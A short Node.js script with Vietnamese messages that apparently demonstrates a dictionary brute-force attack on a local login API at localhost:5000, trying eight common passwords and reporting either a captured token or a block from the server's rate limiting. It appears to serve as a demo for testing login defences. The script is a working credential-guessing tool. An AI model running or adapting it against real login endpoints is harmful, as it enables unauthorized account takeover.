const fs = require('fs');

async function simulateBruteForce() {
  const targetUsername = 'test';
  const passwordsToTry = ['password', 'admin', 'qwerty', '123456', 'test', 'letmein', '123', 'root'];
  
  console.log(`\n================================`);
  console.log(`💥 KHỞI ĐỘNG BRUTE FORCE BOT...`);
  console.log(`Mục tiêu: username "${targetUsername}"`);
  console.log(`Danh sách mật khẩu từ điển: ${passwordsToTry.length} từ`);
  console.log(`================================\n`);

  let foundPassword = null;

  for (let i = 0; i < passwordsToTry.length; i++) {
    const attemptedPassword = passwordsToTry[i];
    console.log(`[>>] Đang thử (${i+1}/${passwordsToTry.length}): ${targetUsername}:${attemptedPassword}`);
    
    try {
      const response = await fetch('http://localhost:5000/api/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: targetUsername, password: attemptedPassword })
      });
      
      const data = await response.json();
      
      if (response.status === 200) {
        console.log(`\n✅ [BINGO!] Hack thành công!`);
        console.log(`🔓 Thông tin chính xác -> Username: ${targetUsername} | Password: ${attemptedPassword}`);
        console.log(`🎟️ Token lấy được: ${data.token.substring(0, 30)}...`);
        foundPassword = attemptedPassword;
        break; // Dừng script khi đã tìm ra mật khẩu
      } else if (response.status === 429) {
        console.log(`\n❌ [TRỞ VẬN!] Server đã phát hiện tấn công. IP hiện tại đã bị khoá tĩnh!`);
        console.log(`🛑 Thông báo từ máy chủ: ${data.message}`);
        console.log(`🚫 Cuộc tấn công thất bại. Script bị ép buộc dừng lại sớm ở từ khóa thứ ${i+1}.`);
        break; // Dừng script khi bị block
      } else {
        console.log(`[--] Thất bại (HTTP ${response.status}): Sai mật khẩu m.\n`);
      }
      
    } catch (error) {
      console.log(`[!!] Lỗi kết nối: ${error.message}\n`);
    }
    
    // Tốc độ dò trung bình của bot
    await new Promise(resolve => setTimeout(resolve, 200));
  }
  
  console.log(`\n================================`);
  if (foundPassword) {
    console.log(`💣 CHIẾN DỊCH BRUTE FORCE HOÀN TẤT - THÀNH CÔNG!`);
  } else {
    console.log(`🛡️ CHIẾN DỊCH BRUTE FORCE BỊ HẠ GỤC BỞI HỆ THỐNG PHÒNG NGỰ!`);
  }
  console.log(`================================\n`);
}

simulateBruteForce();
